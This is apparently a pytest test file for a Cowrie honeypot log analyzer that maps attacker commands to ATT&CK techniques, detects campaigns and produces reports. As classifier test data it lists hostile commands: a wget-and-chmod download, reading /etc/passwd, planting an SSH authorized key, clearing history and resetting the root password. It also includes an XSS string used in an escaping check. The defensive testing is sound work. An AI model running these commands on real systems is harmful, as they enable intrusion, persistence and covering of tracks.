"""Tests for analyze.py. Run from the analysis/ folder:  python3 -m pytest -q"""
import ipaddress
import json
import os
import shutil
import sys
from datetime import datetime, timezone

import pytest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))

import analyze  # noqa: E402

DATA = os.path.join(HERE, "data")
LOGS = os.path.join(DATA, "cowrie.jsonl*")
DOWNLOADS = os.path.join(DATA, "downloads")
ELF_SHA = "d0ca413f4db15874b80b535abbb676f6718bbe40975cc151df8546bed37e9a1d"


def stats(**filters):
    return analyze.build_stats(LOGS, analyze.Filters(**filters))


def run(capsys, *args):
    code = analyze.main([*args, "--logs", LOGS, "--downloads-dir", DOWNLOADS, "--no-color"])
    return code, capsys.readouterr()


# -- reading ---------------------------------------------------------------

def test_loads_events_and_skips_broken_lines():
    s = stats()
    assert s.total == 90            # the broken last line is ignored
    assert s.by_type["cowrie.session.connect"] == 11
    assert s.protocols == {"ssh": 7, "telnet": 4}


def test_missing_logs_give_a_clear_error():
    with pytest.raises(FileNotFoundError, match="cowrie"):
        list(analyze.iter_events("/does/not/exist/*"))


def test_rotated_files_are_all_read(tmp_path):
    shutil.copy(os.path.join(DATA, "cowrie.jsonl"), tmp_path / "cowrie.json.2026-12-18")
    shutil.copy(os.path.join(DATA, "cowrie.jsonl"), tmp_path / "cowrie.json")
    s = analyze.build_stats(str(tmp_path / "cowrie.json*"), analyze.Filters())
    assert s.total == 180


# -- filters ---------------------------------------------------------------

def test_exclude_ip_drops_whole_sessions():
    s = stats(exclude=[ipaddress.ip_network("192.0.2.1/32")])
    assert "192.0.2.1" not in s.ips
    assert "root:mytest" not in s.credentials


def test_exclude_network():
    s = stats(exclude=[ipaddress.ip_network("198.51.100.0/24")])
    assert s.protocols.get("telnet", 0) == 0


def test_since_and_protocol():
    since = datetime(2026, 12, 19, tzinfo=timezone.utc)
    s = stats(since=since, protocol="ssh")
    assert set(s.ips) == {"192.0.2.77", "203.0.113.60", "2001:db8:abcd:12::5"}


def test_parse_when_relative_and_absolute():
    assert analyze.parse_when("2026-12-20").tzinfo is not None
    assert analyze.parse_when("7d") < datetime.now(timezone.utc)
    with pytest.raises(Exception):
        analyze.parse_when("yesterday")


# -- analysis --------------------------------------------------------------

def test_credentials_and_commands():
    s = stats()
    assert s.credentials.most_common(1) == [("admin:admin", 4)]
    assert s.usernames["root"] == 5         # includes the public-key attempt
    assert s.commands["uname -s -v -n -r -m"] == 4


@pytest.mark.parametrize("command,expected", [
    ("uname -a", {"T1082"}),
    ("cat /etc/passwd", {"T1087.001"}),
    ("wget http://x/y; chmod +x y", {"T1105", "T1222.002"}),
    ("echo key >> ~/.ssh/authorized_keys", {"T1098.004"}),
    ("history -c", {"T1070.003"}),
    ("/bin/busybox ABCDE", {"T1497.001"}),
    ("echo 'root:x' | chpasswd", {"T1098"}),
    ("ls -la", set()),
])
def test_classify_command(command, expected):
    assert {t.attack_id for t in analyze.classify_command(command)} == expected


def test_campaign_detection():
    campaigns = stats().campaigns(min_sessions=3)
    assert len(campaigns) == 1
    c = campaigns[0]
    assert c["sessions"] == 4 and c["ips"] == 4 and c["subnets"] == 1
    assert c["protocols"] == ["telnet"]


def test_behaviour_heuristic():
    behaviours = stats().behaviours()
    assert behaviours["automated"] == 4
    assert behaviours["likely human"] == 1
    assert behaviours["scan / no login"] == 3


def test_proxy_and_downloads():
    s = stats()
    assert s.proxy_targets == {"mail.example.com:25": 1}
    assert ELF_SHA in s.downloads
    assert s.downloads[ELF_SHA].ips == {"203.0.113.50"}
    assert s.failed_downloads["http://198.51.100.201/dead.sh"] == 1


def test_identify_file(tmp_path):
    assert analyze.identify_file(os.path.join(DOWNLOADS, ELF_SHA)) == "ELF 32-bit ARM (little-endian)"
    mips = tmp_path / "mips"
    mips.write_bytes(b"\x7fELF\x01\x02\x01" + b"\x00" * 9 + b"\x00\x02" + b"\x00\x08" + b"\x00" * 44)
    assert analyze.identify_file(str(mips)) == "ELF 32-bit MIPS (big-endian)"
    assert analyze.identify_file(str(tmp_path / "nothing")) == "missing"


def test_anonymize_and_subnets():
    assert analyze.anonymize_ip("203.0.113.7") == "203.0.113.x"
    assert analyze.anonymize_ip("2001:db8:abcd:12::5") == "2001:db8:abcd::x/48"
    assert analyze.subnet_of("198.51.100.13") == "198.51.100.0/24"


# -- output ----------------------------------------------------------------

def test_html_report_escapes_attacker_input(tmp_path, capsys):
    out = tmp_path / "r.html"
    code, _ = run(capsys, "report", "-o", str(out), "--top", "50")
    assert code == 0
    page = out.read_text()
    assert "<script>alert(1)</script>" not in page
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in page
    assert "Content-Security-Policy" in page


def test_summary_json(capsys):
    code, out = run(capsys, "summary", "--json")
    data = json.loads(out.out)
    assert code == 0
    assert data["overview"]["sessions"] == 11
    assert data["downloads"][0]["type"]


def test_default_subcommand_is_summary(capsys):
    code, out = run(capsys, "--sections", "overview")
    assert code == 0 and "Cowrie honeypot summary" in out.out


def test_iocs_csv_anonymized(capsys):
    code, out = run(capsys, "iocs", "--format", "csv", "--anonymize")
    lines = out.out.strip().splitlines()
    assert lines[0] == "type,value,count,first_seen,last_seen"
    assert any(line.startswith("sha256," + ELF_SHA) for line in lines)
    assert not any("203.0.113.50" in line for line in lines)


def test_ip_and_session_commands(capsys):
    code, out = run(capsys, "ip", "203.0.113.50")
    assert code == 0 and "T1098.004" in out.out
    code, out = run(capsys, "session", "human0001")
    assert code == 0 and "DOWNLOAD" in out.out and "history -c" in out.out
    code, out = run(capsys, "session", "camp")
    assert code == 1 and "matches 4 sessions" in out.out


# -- enrichment (no network: http_json is replaced) -------------------------

def test_enricher_uses_cache(tmp_path, monkeypatch):
    calls = []

    def fake_http(url, headers=None, data=None, timeout=20):
        calls.append(url)
        return [{"status": "success", "query": "8.8.8.8", "countryCode": "US",
                 "country": "United States", "as": "AS15169 Google LLC", "isp": "Google"}]

    monkeypatch.setattr(analyze, "http_json", fake_http)
    cache = tmp_path / "cache.json"
    e = analyze.Enricher(str(cache))
    assert e.geo(["8.8.8.8", "10.0.0.1"])["8.8.8.8"]["country"] == "US"  # private IP skipped
    e.save()
    e2 = analyze.Enricher(str(cache))
    assert e2.geo(["8.8.8.8"])["8.8.8.8"]["asn"].startswith("AS15169")
    assert len(calls) == 1  # second lookup came from the cache
